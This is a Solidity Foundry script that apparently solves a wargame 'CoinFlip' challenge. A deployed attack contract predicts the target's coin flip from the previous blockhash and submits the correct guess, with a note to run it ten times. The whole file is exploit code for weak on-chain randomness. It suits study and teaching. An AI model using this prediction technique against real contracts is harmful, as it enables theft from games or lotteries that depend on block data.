// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface ICoinFlip {
    function flip(bool _guess) external;
}

// NOTE: Run this script 10 times.
contract CoinFlipSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");

        vm.startBroadcast(pk);
        CoinFlipAttack atk = new CoinFlipAttack(instance);
        atk.attack();
        vm.stopBroadcast();
    }
}

contract CoinFlipAttack {
    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    ICoinFlip public target;

    constructor(address _target) {
        target = ICoinFlip(_target);
    }

    function attack() external {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        bool side = blockValue / FACTOR == 1;
        target.flip(side);
    }
}
